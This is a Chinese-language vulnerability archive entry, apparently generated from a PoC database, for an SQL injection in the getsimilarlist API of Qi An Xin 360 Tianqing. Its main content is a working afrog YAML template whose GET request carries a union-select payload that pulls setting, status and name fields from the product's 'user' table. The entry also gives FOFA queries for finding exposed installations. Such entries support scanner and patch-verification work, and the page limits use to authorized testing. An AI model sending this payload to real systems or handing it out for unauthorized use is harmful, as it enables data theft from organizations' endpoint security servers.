---
title: 'qianxin-360tianqing-getsimilarlist-sqli: 奇安信360天擎getsimilarlistSQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 奇安信
product: 奇安信360天擎
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-360tianqing-getsimilarlist-sqli.yaml
biupoc_url: https://poc.biu.life/ti/zdATYCDn0AkZ-S2oRTBh5pV3vKD15XhFRi3gJiApxcA-d4zYm7UTozxhmWj35IP8rFlvwiRm6VK5LrrMIx8X9MCT5JKmDcuX8lNpEpBqCXzE3LNm4TTAC5zFzPUPMASpjo3MQw
references:
- https://cn-sec.com/archives/2207272.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%A5%87%E5%AE%89%E4%BF%A1360%E5%A4%A9%E6%93%8EgetsimilarlistSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/yujiangxian/pocwiki/blob/main/360/360%E5%A4%A9%E6%93%8E%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fgetsimilarlist%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/tag/%E5%A5%87%E5%AE%89%E4%BF%A1360%E5%A4%A9%E6%93%8E
- https://github.com/DarkZ8854/ppp2
---

# qianxin-360tianqing-getsimilarlist-sqli: 奇安信360天擎getsimilarlistSQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zdATYCDn0AkZ-S2oRTBh5pV3vKD15XhFRi3gJiApxcA-d4zYm7UTozxhmWj35IP8rFlvwiRm6VK5LrrMIx8X9MCT5JKmDcuX8lNpEpBqCXzE3LNm4TTAC5zFzPUPMASpjo3MQw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：奇安信360天擎
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

奇安信360天擎getsimilarlistSQL注入漏洞fofa: body="/task/index/detail?id={item.id}"fofa: title="360新天擎"

## PoC

```yaml
id: qianxin-360tianqing-getsimilarlist-sqli

info:
  name: 奇安信360天擎getsimilarlistSQL注入漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    奇安信360天擎getsimilarlistSQL注入漏洞
    fofa: body="/task/index/detail?id={item.id}"
    fofa: title="360新天擎"
  reference:
    - https://github.com/wy876/POC/blob/84a643dc1828024ec043f88a682848a0f059d45c/%E5%A5%87%E5%AE%89%E4%BF%A1360%E5%A4%A9%E6%93%8EgetsimilarlistSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: qianxin,360tianqing,sqli
  created: 2023/11/21

rules:
  r0:
    request:
      method: GET
      path: /api/client/getsimilarlist?status[0,1%29+union+all+select+%28%2F%2A%2150000select%2A%2F+79787337%29%2C+setting%2C+setting%2C+status%2C+name%2C+create_time+from+%22user%22+where+1+in+%281]=1&status[0]=1
    expression: |
      response.status == 200 && 
      response.headers["content-type"].contains("application/json") && 
      response.body.bcontains(b'"reason"') &&
      response.body.bcontains(b'"similar"') &&
      response.body.bcontains(b'"result"') &&
      response.body.bcontains(b'"list"')
expression: r0()
```

独立文件：[`pocs/2025/2025_qianxin-360tianqing-getsimilarlist-sqli-奇安信360天擎getsimilarlistsql注入漏洞.yaml`](../../pocs/2025/2025_qianxin-360tianqing-getsimilarlist-sqli-奇安信360天擎getsimilarlistsql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-360tianqing-getsimilarlist-sqli.yaml
- https://cn-sec.com/archives/2207272.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%A5%87%E5%AE%89%E4%BF%A1360%E5%A4%A9%E6%93%8EgetsimilarlistSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/yujiangxian/pocwiki/blob/main/360/360%E5%A4%A9%E6%93%8E%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fgetsimilarlist%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/tag/%E5%A5%87%E5%AE%89%E4%BF%A1360%E5%A4%A9%E6%93%8E
- https://github.com/DarkZ8854/ppp2
